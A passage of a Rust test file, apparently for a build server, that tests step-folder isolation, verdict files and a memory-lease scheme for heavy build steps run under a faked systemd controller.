    let fresh = t.path().join("fresh");
    make_job_dir(&fresh, &job).unwrap();
    assert_eq!(std::fs::metadata(&fresh).unwrap().permissions().mode() & 0o7777, 0o700);
    assert_eq!(std::fs::metadata(fresh.join("job.json")).unwrap().permissions().mode() & 0o777, 0o600);
}

#[test]
fn a_later_step_cannot_change_an_earlier_steps_folder() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    let sh = |script: &str| Job {
        who: Who::Build,
        action: Action::Run { argv: vec!["/bin/sh".into(), "-c".into(), script.into()], cwd: t.path().to_path_buf() },
        env: BTreeMap::from([("PATH".into(), "/usr/bin:/bin".into())]),
        timeout_s: 30,
    };
    let job = d.job("7-x");
    assert!(run_step(&Direct, &d, "7-x", "first", sh(&format!("echo first; echo made > {}/made", job.display()))).unwrap().ok);
    // The later step rewrites everything at the paths where the earlier step ran: they are
    // its own new folder now, and the earlier one has moved under steps/.
    let later = format!("echo later > {0}/made; echo later >> {0}/log; ls {0} > {0}/seen", job.display());
    assert!(run_step(&Direct, &d, "7-x", "second", sh(&later)).unwrap().ok);
    let first = d.step("7-x", "first");
    assert_eq!(std::fs::read_to_string(first.join("log")).unwrap(), "first\n");
    assert_eq!(std::fs::read_to_string(first.join("made")).unwrap(), "made\n");
    let seen = std::fs::read_to_string(d.step("7-x", "second").join("seen")).unwrap();
    assert_eq!(seen.lines().collect::<Vec<_>>(), ["job.json", "log", "made", "seen"], "only its own folder: {seen}");
    assert!(!d.job("7-x").exists(), "no step is running");
    assert_eq!(std::fs::read_to_string(d.results.join("7-x")).unwrap(), "0 success\n0 success\n");
}

#[test]
fn eight_steps_on_one_tag_each_take_their_own_verdict() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    for i in 0..8 {
        let job = Job {
            who: if i % 2 == 0 { Who::Fetch } else { Who::Build },
            action: Action::Run { argv: vec!["/bin/sh".into(), "-c".into(), format!("exit {}", i % 3)], cwd: t.path().to_path_buf() },
            env: BTreeMap::new(),
            timeout_s: 30,
        };
        let r = run_step(&Direct, &d, "3-abc", &format!("s{i}"), job).unwrap();
        assert_eq!(r.ok, i % 3 == 0, "step {i}");
    }
    let lines: Vec<String> = std::fs::read_to_string(d.results.join("3-abc")).unwrap().lines().map(str::to_string).collect();
    assert_eq!(lines, ["0 success", "1 exit-code", "2 exit-code", "0 success", "1 exit-code", "2 exit-code", "0 success", "1 exit-code"]);
    // Every step's TMPDIR is its user's own, in the tag's work/; root's seal removes an empty one
    // at each step's end, so a finished operation leaves work/ empty.
    assert!(!d.work("3-abc").join("tmp-fetch").exists() && !d.work("3-abc").join("tmp-build").exists());
    clean_tag(&Direct, &d, "3-abc");
    assert!(!d.builds.join("3-abc").exists(), "the tag's build folder is gone");
    assert_eq!(std::fs::read_dir(d.steps.join("3-abc")).unwrap().count(), 8, "its steps are kept");
}

/// A systemd that runs nothing: each start appends the next scripted verdict (maybe after
/// a delay, in two halves), and each unit reports the state it is told to. A start of a
/// heavy unit follows the next scripted [`FakeHeavy`] instead.
struct FakeCtl {
    results: PathBuf,
    verdicts: std::sync::Mutex<std::collections::VecDeque<&'static str>>,
    delay: Duration,
    states: std::sync::Mutex<BTreeMap<String, String>>,
    calls: std::sync::Mutex<Vec<String>>,
    /// Leave the file mode 000 this long after each append (root's chown not done yet).
    unreadable: Duration,
    heavy: std::sync::Mutex<std::collections::VecDeque<FakeHeavy>>,
    /// What `systemctl show` says of a heavy unit while systemd has it loaded.
    status: std::sync::Mutex<BTreeMap<String, UnitStatus>>,
}
/// What a fake `gshank-build-heavy@` start does: its lease program's `admit` in ExecStartPre.
#[derive(Debug, Clone, Copy)]
enum FakeHeavy {
    /// Activating this long (queued for memory), then admitted: active, then the next
    /// scripted verdict, or, with none, running until stopped.
    Admit(Duration),
    /// ExecStartPre exits with this code; the stop-post runs this long (status readable),
    /// then root's line (no exit status: the job never ran) and the unit is unloaded.
    Refuse(i32, Duration),
    /// As `Refuse`, but unloaded before the server could read how ExecStartPre ended.
    RefuseUnseen,
    /// systemd's start limit: ExecStartPre killed, SERVICE_RESULT=timeout.
    StartTimeout,
    /// ExecStartPre exits with this code and the unit fails, but no line ever comes (the
    /// stop-post itself failed).
    RefuseNoLine(i32),
    /// Activating until stopped.
    Hang,
    /// Root's seal refuses the start (its ExecStartPre, before the lease's): the lease program
    /// never runs, so the last ExecStartPre has no end, and root's stop writes "seal failed".
    SealRefused,
}
impl FakeCtl {
    fn new(results: PathBuf, verdicts: &[&'static str], delay: Duration) -> Self {
        Self {
            results,
            verdicts: std::sync::Mutex::new(verdicts.iter().copied().collect()),
            delay,
            states: Default::default(),
            calls: Default::default(),
            unreadable: Duration::ZERO,
            heavy: Default::default(),
            status: Default::default(),
        }
    }
    fn heavy(self, script: &[FakeHeavy]) -> Self {
        *self.heavy.lock().unwrap() = script.iter().copied().collect();
        self
    }
    fn set(&self, unit: &str, active: &str, start_pre: Option<ExecEnd>) {
        self.status.lock().unwrap().insert(unit.to_string(), UnitStatus { active: active.into(), start_pre });
    }
    /// Unload `unit`, or every loaded unit a glob like `gshank-build-heavy@*.service` matches.
    fn unload(&self, unit: &str) {
        let mut st = self.status.lock().unwrap();
        match unit.split_once('*') {
            Some((pre, post)) => st.retain(|u, _| !(u.starts_with(pre) && u.ends_with(post) && u.len() >= pre.len() + post.len())),
            None => {
                st.remove(unit);
            }
        }
    }
    /// A line as root's stop-post appends it.
    fn append_line(&self, unit: &str, line: &str) {
        let tag = unit.split_once('@').unwrap().1.trim_end_matches(".service");
        std::io::Write::write_all(&mut std::fs::OpenOptions::new().create(true).append(true).open(self.results.join(tag)).unwrap(), format!("{line}\n").as_bytes()).unwrap();
    }
    /// The unit's next scripted verdict, appended as root's stop-post would; false if none.
    fn append_verdict(&self, unit: &str) -> bool {
        let tag = unit.split_once('@').unwrap().1.trim_end_matches(".service").to_string();
        let Some(v) = self.verdicts.lock().unwrap().pop_front() else { return false };
        let (path, delay, unreadable) = (self.results.join(&tag), self.delay, self.unreadable);
        let append = move |s: &str| std::io::Write::write_all(&mut std::fs::OpenOptions::new().create(true).append(true).open(&path).unwrap(), s.as_bytes()).unwrap();
        if !unreadable.is_zero() {
            let path = self.results.join(tag);
            append(&format!("{v}\n"));
            set_mode(&path, 0o000);
            std::thread::spawn(move || {
                std::thread::sleep(unreadable);
                set_mode(&path, 0o640);
            });
        } else if delay.is_zero() {
            append(&format!("{v}\n"));
        } else {
            std::thread::spawn(move || {
                let (a, b) = v.split_at(1);
                std::thread::sleep(delay);
                append(a);
                std::thread::sleep(delay);
                append(&format!("{b}\n"));
            });
        }
        true
    }
}
fn set_mode(p: &Path, mode: u32) {
    use std::os::unix::fs::PermissionsExt;
    std::fs::set_permissions(p, std::fs::Permissions::from_mode(mode)).unwrap();
}
impl Ctl for std::sync::Arc<FakeCtl> {
    fn start(&self, unit: &str) -> Result<()> {
        self.calls.lock().unwrap().push(format!("start {unit}"));
        if !unit.starts_with(&format!("{HEAVY_TEMPLATE}@")) {
            self.append_verdict(unit);
            return Ok(());
        }
        let what = self.heavy.lock().unwrap().pop_front().expect("a scripted heavy start");
        let (c, unit) = (self.clone(), unit.to_string());
        c.set(&unit, "activating", None);
        std::thread::spawn(move || match what {
            FakeHeavy::Admit(after) => {
                std::thread::sleep(after);
                if c.status.lock().unwrap().get(&unit).is_none() {
                    return; // stopped while it waited
                }
                c.set(&unit, "active", Some(ExecEnd::Exited(0)));
                if c.append_verdict(&unit) {
                    c.unload(&unit);
                }
            }
            FakeHeavy::Refuse(code, window) => {
                std::thread::sleep(Duration::from_millis(20));
                c.set(&unit, "deactivating", Some(ExecEnd::Exited(code)));
                std::thread::sleep(window);
                c.append_line(&unit, "exit-code");
                c.unload(&unit);
            }
            FakeHeavy::RefuseUnseen => {
                c.unload(&unit);
                c.append_line(&unit, "exit-code");
            }
            FakeHeavy::StartTimeout => {
                std::thread::sleep(Duration::from_millis(20));
                c.set(&unit, "deactivating", Some(ExecEnd::Signal("TERM".into())));
                std::thread::sleep(Duration::from_millis(30));
                c.append_line(&unit, "timeout");
                c.unload(&unit);
            }
            FakeHeavy::RefuseNoLine(code) => c.set(&unit, "failed", Some(ExecEnd::Exited(code))),
            FakeHeavy::Hang => {}
            FakeHeavy::SealRefused => {
                std::thread::sleep(Duration::from_millis(20));
                c.set(&unit, "failed", None);
                c.append_line(&unit, "seal failed");
                c.unload(&unit);
            }
        });
        Ok(())
    }
    fn stop(&self, units: &[String]) {
        self.calls.lock().unwrap().push(format!("stop {}", units.join(" ")));
        for u in units {
            self.unload(u);
        }
    }
    fn active_state(&self, unit: &str) -> String {
        if let Some(s) = self.status.lock().unwrap().get(unit) {
            return s.active.clone();
        }
        self.states.lock().unwrap().get(unit).cloned().unwrap_or_else(|| "inactive".into())
    }
    fn unit_status(&self, unit: &str) -> UnitStatus {
        let known = self.status.lock().unwrap().get(unit).cloned();
        known.unwrap_or_else(|| UnitStatus { active: self.active_state(unit), start_pre: None })
    }
}

fn fake_systemd(ctl: &std::sync::Arc<FakeCtl>) -> Systemd {
    Systemd::with(Box::new(ctl.clone()), Duration::from_millis(300), Duration::from_millis(200), Duration::from_millis(10))
}

fn quick(who: Who, timeout_s: u64) -> Job {
    Job { who, action: Action::Clean { path: PathBuf::from("/nonexistent") }, env: BTreeMap::new(), timeout_s }
}

/// A heavy step of `tag` through `run_step_heavy`; what it says is kept.
fn heavy_step(r: &Systemd, d: &Dirs, tag: &str, step: &str, job: Job) -> (Result<JobResult>, Vec<String>) {
    let mut said = vec![];
    let res = run_step_heavy(r, d, tag, step, job, &mut |l: &str| said.push(l.to_string()));
    (res, said)
}

#[test]
fn with_the_lease_off_every_step_makes_todays_calls() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &["0 success", "0 success", "0 success"], Duration::ZERO));
    let r = fake_systemd(&ctl);
    assert_eq!(r.lease(), MemoryLease::Off);
    let (res, said) = heavy_step(&r, &d, "43-o", "build", quick(Who::Build, 5));
    assert!(res.unwrap().ok);
    assert!(said.is_empty(), "nothing about memory: {said:?}");
    assert!(run_step(&r, &d, "43-o", "copy", quick(Who::Build, 5)).unwrap().ok);
    assert!(heavy_step(&r, &d, "43-o", "fetch", quick(Who::Fetch, 5)).0.unwrap().ok);
    r.stop_all();
    r.stop_jobs(&["7-*"]);
    assert!(r.tag_at_rest("43-o").is_ok());
    // What each did before heavy steps had their own unit, gshank-build@ for every build-user step; only the stops
    // also reach a heavy unit left from when the lease was on, in a call of their own.
    assert_eq!(
        *ctl.calls.lock().unwrap(),
        [
            "start gshank-build@43-o.service",
            "start gshank-build@43-o.service",
            "start gshank-fetch@43-o.service",
            "stop gshank-fetch@*.service gshank-build@*.service",
            "stop gshank-build-heavy@*.service",
            "stop gshank-fetch@7-*.service gshank-build@7-*.service",
            "stop gshank-build-heavy@7-*.service",
        ]
    );
}

/// Challenger M1: the lease turned off (or the server restarted) while a heavy step runs.
/// Its unit still holds the folder and the lease: it is not at rest, and the stops reach it.
#[test]
fn a_heavy_unit_left_running_with_the_lease_off_is_waited_for_and_stopped() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO));
    let r = fake_systemd(&ctl);
    assert_eq!(r.lease(), MemoryLease::Off);
    ctl.set("gshank-build-heavy@44-x.service", "active", Some(ExecEnd::Exited(0)));
    let e = r.tag_at_rest("44-x").unwrap_err();
    assert!(e.downcast_ref::<Abandoned>().is_some_and(|a| a.unit == "gshank-build-heavy@44-x.service"), "{e:#}");
    // Not swept: a later start of the tag is refused too.
    assert!(run_step(&r, &d, "44-x", "copy", quick(Who::Build, 5)).is_err());
    ctl.set("gshank-build-heavy@45-y.service", "active", Some(ExecEnd::Exited(0)));
    r.stop_all();
    assert_eq!(r.ctl.active_state("gshank-build-heavy@45-y.service"), "inactive");
    assert!(ctl.calls.lock().unwrap().iter().any(|c| c == "stop gshank-build-heavy@*.service"));
    ctl.set("gshank-build-heavy@46-z.service", "active", Some(ExecEnd::Exited(0)));
    r.stop_jobs(&["46-z"]);
    assert!(ctl.calls.lock().unwrap().iter().any(|c| c == "stop gshank-build-heavy@46-z.service"));
}

#[test]
fn with_the_lease_on_only_heavy_steps_run_in_the_heavy_unit_and_the_log_says_it_waits() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    let ctl = std::sync::Arc::new(
        FakeCtl::new(d.results.clone(), &["0 success", "1 exit-code", "0 success", "0 success"], Duration::ZERO)
            .heavy(&[FakeHeavy::Admit(Duration::from_millis(250)), FakeHeavy::Admit(Duration::ZERO)]),
    );
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit);
    let (res, said) = heavy_step(&r, &d, "42-a", "build", quick(Who::Build, 5));
    assert!(res.unwrap().ok);
    assert_eq!(said.len(), 2, "{said:?}");
    assert_eq!(said[0], WAITING_FOR_MEMORY);
    assert_eq!(said[0], "waiting for memory (lease, 20G, up to 30 min)");
    assert!(said[1].starts_with("memory granted after ") && said[1].ends_with(" s"), "{said:?}");
    // The verdict is still the unit's own.
    let (res, said) = heavy_step(&r, &d, "42-a", "test", quick(Who::Build, 5));
    assert!(!res.unwrap().ok);
    assert!(said.iter().any(|l| l.starts_with("memory granted after ")), "{said:?}");
    // The small steps, and every fetch step, stay where they were.
    assert!(run_step(&r, &d, "42-a", "copy", quick(Who::Build, 5)).unwrap().ok);
    assert!(heavy_step(&r, &d, "42-a", "fetch", quick(Who::Fetch, 5)).0.unwrap().ok);
    let starts: Vec<String> = ctl.calls.lock().unwrap().iter().filter(|c| c.starts_with("start ")).cloned().collect();
    assert_eq!(starts, ["start gshank-build-heavy@42-a.service", "start gshank-build-heavy@42-a.service", "start gshank-build@42-a.service", "start gshank-fetch@42-a.service"]);
    // Stopping and sweeping reach the heavy units too.
    ctl.calls.lock().unwrap().clear();
    r.stop_all();
    r.stop_jobs(&["7-*"]);
    assert_eq!(
        *ctl.calls.lock().unwrap(),
        [
            "stop gshank-fetch@*.service gshank-build@*.service",
            "stop gshank-build-heavy@*.service",
            "stop gshank-fetch@7-*.service gshank-build@7-*.service",
            "stop gshank-build-heavy@7-*.service",
        ]
    );
    ctl.set("gshank-build-heavy@42-a.service", "deactivating", None);
    assert!(r.tag_at_rest("42-a").is_err(), "a heavy unit not at rest holds its tag");
}

#[test]
fn a_heavy_steps_time_limit_counts_from_the_grant() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    // A wait longer than the step's limit and the margin together (0 s + 300 ms) is not
    // a timeout: the limit starts once memory is granted.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &["0 success"], Duration::ZERO).heavy(&[FakeHeavy::Admit(Duration::from_millis(500))]));
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit);
    let (res, said) = heavy_step(&r, &d, "45-t", "build", quick(Who::Build, 0));
    assert!(res.unwrap().ok, "{said:?}");
    // Granted and then out of time: stopped, and a timeout.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO).heavy(&[FakeHeavy::Admit(Duration::ZERO)]));
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit);
    let e = heavy_step(&r, &d, "45-u", "test", quick(Who::Build, 0)).0.unwrap_err();
    assert!(e.downcast_ref::<Timeout>().is_some(), "{e:#}");
    assert!(ctl.calls.lock().unwrap().contains(&"stop gshank-build-heavy@45-u.service".to_string()));
}

/// Challenger S2: a refused lease whose verdict line never comes is reported soon after the
/// unit is down, as no lease, not at the start limit.
#[test]
fn a_refused_lease_without_a_verdict_line_is_reported_once_the_unit_is_down() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO).heavy(&[FakeHeavy::RefuseNoLine(75)]));
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit).start_limit(Duration::from_secs(20));
    let at = Instant::now();
    let (res, said) = heavy_step(&r, &d, "48-n", "build", quick(Who::Build, 5));
    let e = res.unwrap_err();
    assert!(at.elapsed() < Duration::from_secs(5), "reported after {:?}", at.elapsed());
    assert!(e.downcast_ref::<NoLease>().is_some(), "{e:#}");
    assert!(format!("{e:#}").contains("exit 75"), "{e:#}");
    assert!(said.is_empty() || said == [WAITING_FOR_MEMORY], "{said:?}");
}

#[test]
fn the_lease_programs_refusals_are_no_lease_never_a_failed_build() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    for (i, code) in [75, 76, 79, 64, 78].into_iter().enumerate() {
        let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO).heavy(&[FakeHeavy::Refuse(code, Duration::from_millis(150))]));
        let r = fake_systemd(&ctl).leasing(MemoryLease::Unit);
        let (res, said) = heavy_step(&r, &d, "44-r", &format!("s{i}"), quick(Who::Build, 5));
        let e = res.unwrap_err();
        let no = e.downcast_ref::<NoLease>().unwrap_or_else(|| panic!("{code}: {e:#}"));
        assert!(no.why.contains(&format!("exit {code}")), "{code}: {no}");
        let shown = format!("{e:#}");
        assert!(shown.starts_with("no memory lease: ") && shown.ends_with("Nothing in the build failed; build it again later"), "{shown}");
        assert!(!shown.contains("failed:") && !shown.contains("tests failed"), "{shown}");
        assert_eq!(said, [WAITING_FOR_MEMORY], "{code}: waited, never granted");
        assert!(d.step("44-r", &format!("s{i}")).is_dir(), "the step's folder is moved aside as for any other end");
    }
    // Any other exit of ExecStartPre: an error naming the code, not a lease refusal.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO).heavy(&[FakeHeavy::Refuse(3, Duration::from_millis(150))]));
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit);
    let e = heavy_step(&r, &d, "44-r", "other", quick(Who::Build, 5)).0.unwrap_err();
    assert!(e.downcast_ref::<NotStarted>().is_some() && format!("{e:#}").contains("exit code 3"), "{e:#}");
    // systemd's start limit (the lease program never answered): no lease.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO).heavy(&[FakeHeavy::StartTimeout]));
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit);
    let e = heavy_step(&r, &d, "44-r", "limit", quick(Who::Build, 5)).0.unwrap_err();
    assert!(e.downcast_ref::<NoLease>().is_some_and(|n| n.why.contains("start limit")), "{e:#}");
    // Unloaded before the server saw the code: the job never ran, so no lease, and it says so.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO).heavy(&[FakeHeavy::RefuseUnseen]));
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit);
    let e = heavy_step(&r, &d, "44-r", "unseen", quick(Who::Build, 5)).0.unwrap_err();
    assert!(e.downcast_ref::<NoLease>().is_some_and(|n| n.why.contains("before the server read how its ExecStartPre ended")), "{e:#}");
    // No answer at all past the start limit and the margin: stopped, and no lease.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO).heavy(&[FakeHeavy::Hang]));
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit).start_limit(Duration::ZERO);
    let e = heavy_step(&r, &d, "44-r", "hang", quick(Who::Build, 5)).0.unwrap_err();
    assert!(e.downcast_ref::<NoLease>().is_some_and(|n| n.why.contains("no lease came")), "{e:#}");
    assert!(ctl.calls.lock().unwrap().contains(&"stop gshank-build-heavy@44-r.service".to_string()));
}

#[test]
fn a_tag_the_lease_program_cannot_key_is_refused_before_anything_starts() {
    assert!(heavy_tag_ok("123456-0a1b2c3d4e5f"), "a release tag");
    assert!(heavy_tag_ok(&"a".repeat(40)));
    for bad in ["", &"a".repeat(41), "12-ABC", "12_abc", "12.abc", "12-ä"] {
        assert!(!heavy_tag_ok(bad), "{bad:?}");
    }
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO).heavy(&[FakeHeavy::Admit(Duration::ZERO)]));
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit);
    let long = format!("1234567-{}", "0".repeat(33));
    let e = heavy_step(&r, &d, &long, "build", quick(Who::Build, 5)).0.unwrap_err();
    assert!(format!("{e:#}").contains("nothing started"), "{e:#}");
    assert!(ctl.calls.lock().unwrap().is_empty(), "nothing started: {:?}", ctl.calls.lock().unwrap());
}

#[test]
fn systemds_record_of_exec_start_pre_is_read() {
    let st = parse_unit_status(
        "ActiveState=deactivating\nExecStartPre={ path=/usr/local/bin/memlease ; argv[]=/usr/local/bin/memlease --config /etc/xdg/memlease/config.toml admit --class build --mem 20G --max-wait 1800s ; ignore_errors=no ; start_time=[Sun 2026-12-06 15:00:00 UTC] ; stop_time=[Sun 2026-12-06 15:00:01 UTC] ; pid=4242 ; code=exited ; status=76 }\n",
    );
    assert_eq!(st, UnitStatus { active: "deactivating".into(), start_pre: Some(ExecEnd::Exited(76)) });
    let running = parse_unit_status(
        "ActiveState=activating\nExecStartPre={ path=/usr/local/bin/memlease ; argv[]=/usr/local/bin/memlease admit ; ignore_errors=no ; start_time=[Sun 2026-12-06 15:00:00 UTC] ; stop_time=[n/a] ; pid=4242 ; code=(null) ; status=0/0 }\n",
    );
    assert_eq!(running, UnitStatus { active: "activating".into(), start_pre: None });
    let killed = parse_unit_status(
        "ExecStartPre={ path=/x ; argv[]=/x ; ignore_errors=no ; start_time=[n/a] ; stop_time=[n/a] ; pid=7 ; code=killed ; status=15/TERM }\nActiveState=failed\n",
    );
    assert_eq!(killed, UnitStatus { active: "failed".into(), start_pre: Some(ExecEnd::Signal("TERM".into())) });
    assert_eq!(parse_unit_status("ActiveState=inactive\nExecStartPre=\n"), UnitStatus { active: "inactive".into(), start_pre: None });
    assert_eq!(parse_unit_status("").active, "unknown");
}

#[test]
fn the_build_host_runs_heavy_steps_in_the_heavy_unit_when_its_config_says_so() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    let b = "[build]\nmirrors = \"/m\"\nbuilds = \"/b\"\nsteps = \"/s\"\ncargo_home = \"/c\"\ntoolchain = \"/t\"\nresults = \"/r\"\n";
    for (extra, want) in [("memory_lease = \"unit\"\n", "start gshank-build-heavy@46-h.service"), ("", "start gshank-build@46-h.service")] {
        let cfg = crate::buildhost::HostConfig::parse(&format!("artifacts = \"/a\"\nprojects = {{}}\n{b}{extra}")).unwrap();
        let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &["0 success"], Duration::ZERO).heavy(&[FakeHeavy::Admit(Duration::ZERO)]));
        let r = crate::buildhost::host_runner(&cfg, fake_systemd(&ctl));
        assert!(heavy_step(&r, &d, "46-h", &format!("build{}", extra.len()), quick(Who::Build, 5)).0.unwrap().ok);
        assert_eq!(*ctl.calls.lock().unwrap(), [want]);
    }
}

#[test]
fn only_a_releases_build_and_test_steps_are_heavy() {
    // Direct, noting each step that would wait for memory, and saying so as the real runner does.
    struct Spy(std::sync::Mutex<Vec<String>>);
    impl Runner for Spy {
        fn run(&self, d: &Dirs, tag: &str, job: &Job) -> anyhow::Result<JobResult> {
            Direct.run(d, tag, job)
        }
        fn run_heavy(&self, d: &Dirs, tag: &str, job: &Job, say: &mut dyn FnMut(&str)) -> anyhow::Result<JobResult> {
            let Action::Run { argv, .. } = &job.action else { panic!("{:?}", job.action) };
            self.0.lock().unwrap().push(format!("{:?} {}", job.who, argv[1]));
            say(WAITING_FOR_MEMORY);
            Direct.run(d, tag, job)
        }
    }
    let t = tempfile::tempdir().unwrap();
    let (repo, _) = repo(t.path());
    let c = with_tests(&repo, "fn main() {}\n\n#[cfg(test)]\nmod tests {\n    #[test]\n    fn it_adds() {\n        assert_eq!(1 + 1, 2);\n    }\n}\n");
    let d = dirs(t.path());
    let spy = Spy(Default::default());
    let mut lines = vec![];
    release_build(&spy, &d, 7, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |l| lines.push(l.to_string())).unwrap();
    // The default steps (cargo build, nextest) are both covered by these two: nothing more is built.
    assert_eq!(*spy.0.lock().unwrap(), ["Build build", "Build test"]);
    assert_eq!(lines.iter().filter(|l| *l == WAITING_FOR_MEMORY).count(), 2, "in the build's log: {lines:?}");
}

#[test]
fn a_test_step_without_a_lease_is_no_lease_not_failed_tests() {
    // The build step runs; the test step's unit gets no lease, or doesn't start.
    struct NoTests(bool);
    impl Runner for NoTests {
        fn run(&self, d: &Dirs, tag: &str, job: &Job) -> anyhow::Result<JobResult> {
            Direct.run(d, tag, job)
        }
        fn run_heavy(&self, d: &Dirs, tag: &str, job: &Job, _say: &mut dyn FnMut(&str)) -> anyhow::Result<JobResult> {
            let Action::Run { argv, .. } = &job.action else { panic!("{:?}", job.action) };
            match (argv[1].as_str(), self.0) {
                ("test", true) => Err(NoLease { why: gshank_core::lease::admit_refusal(75).unwrap().into() }.into()),
                ("test", false) => {
                    Err(NotStarted { why: "gshank-build-heavy@x.service did not start: its ExecStartPre (the lease program's admit) ended with exit code 3".into() }.into())
                }
                _ => Direct.run(d, tag, job),
            }
        }
    }
    for refused in [true, false] {
        let t = tempfile::tempdir().unwrap();
        let (repo, _) = repo(t.path());
        let c = with_tests(&repo, "fn main() {}\n\n#[cfg(test)]\nmod tests {\n    #[test]\n    fn it_adds() {\n        assert_eq!(1 + 1, 2);\n    }\n}\n");
        let d = dirs(t.path());
        let e = release_build(&NoTests(refused), &d, 8, "hello", &repo.display().to_string(), &c, "v1", &TestSettings::default(), |_| {}).err().expect("refused");
        let shown = format!("{e:#}");
        assert!(!shown.contains("tests failed") && !shown.contains("log unreadable"), "{shown}");
        assert!(shown.contains(if refused { "no memory lease: the lease program isn't answering (exit 75" } else { "exit code 3; nothing in the build ran" }), "{shown}");
        let staged: Vec<_> = std::fs::read_dir(&d.artifacts).unwrap().map(|e| e.unwrap().file_name().into_string().unwrap()).filter(|n| n.ends_with(".stage")).collect();
        assert!(staged.is_empty(), "the stage file is removed: {staged:?}");
    }
}

#[test]
fn a_heavy_step_the_seal_refuses_is_a_failed_step_not_no_lease() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &[], Duration::ZERO).heavy(&[FakeHeavy::SealRefused]));
    let r = fake_systemd(&ctl).leasing(MemoryLease::Unit);
    let (res, said) = heavy_step(&r, &d, "47-s", "build", quick(Who::Build, 5));
    let got = res.unwrap_or_else(|e| panic!("taken for a refused lease: {e:#}"));
    assert!(!got.ok && !got.timed_out, "{got:?}");
    assert!(!said.iter().any(|l| l.starts_with("memory granted")), "{said:?}");
}

#[test]
fn under_systemd_the_nth_start_of_a_tag_takes_the_nth_verdict() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    let script = ["0 success", "1 exit-code", "0 success", "KILL signal", "0 success", "0 timeout", "124 exit-code", "0 success"];
    // Each verdict written slowly, in two halves: a half line is never taken.
    let ctl = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &script, Duration::from_millis(30)));
    let r = fake_systemd(&ctl);
    for (i, want) in script.iter().enumerate() {
        let who = if i < 5 { Who::Fetch } else { Who::Build };
        let got = run_step(&r, &d, "9-abc", &format!("s{i}"), quick(who, 5)).unwrap();
        let (ok, timed_out) = unit_verdict(want);
        assert_eq!((got.ok, got.timed_out), (ok, timed_out), "step {i}: {want}");
        assert!(d.step("9-abc", &format!("s{i}")).join("job.json").is_file(), "step {i} moved out of reach");
    }
    let calls = ctl.calls.lock().unwrap().clone();
    assert_eq!(calls.iter().filter(|c| *c == "start gshank-fetch@9-abc.service").count(), 5, "{calls:?}");
    assert_eq!(calls.iter().filter(|c| *c == "start gshank-build@9-abc.service").count(), 3, "{calls:?}");
    // A verdict file a previous server left (the same tag started before this runner
    // existed) is counted from, not read from its first line.
    let fresh = std::sync::Arc::new(FakeCtl::new(d.results.clone(), &["1 exit-code"], Duration::ZERO));
    let got = run_step(&fake_systemd(&fresh), &d, "9-abc", "again", quick(Who::Fetch, 5)).unwrap();
    assert!(!got.ok, "the ninth line, not the first: {got:?}");
}

#[test]
fn under_systemd_a_verdict_file_not_yet_readable_is_waited_for() {
    let t = tempfile::tempdir().unwrap();
    let d = dirs(t.path());
    std::fs::create_dir_all(&d.results).unwrap();
    // Each verdict appended, then unreadable for a while (as root's, before its chown).
    let mut c = FakeCtl::new(d.results.clone(), &["0 success", "1 exit-code"], Duration::ZERO);
    c.unreadable = Duration::from_millis(60);
    let ctl = std::sync::Arc::new(c);
    let r = fake_systemd(&ctl);
    assert!(run_step(&r, &d, "4-u", "s0", quick(Who::Fetch, 5)).unwrap().ok);
    // The second start counts from a file still unreadable a moment longer.
    std::thread::sleep(Duration::from_millis(100));
    let p = d.results.join("4-u");
    set_mode(&p, 0o000);
    let p2 = p.clone();
    let fix = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(30));
        set_mode(&p2, 0o640);
    });
    assert!(!run_step(&r, &d, "4-u", "s1", quick(Who::Build, 5)).unwrap().ok, "the second line, not the first");
    fix.join().unwrap();
    std::thread::sleep(Duration::from_millis(100));
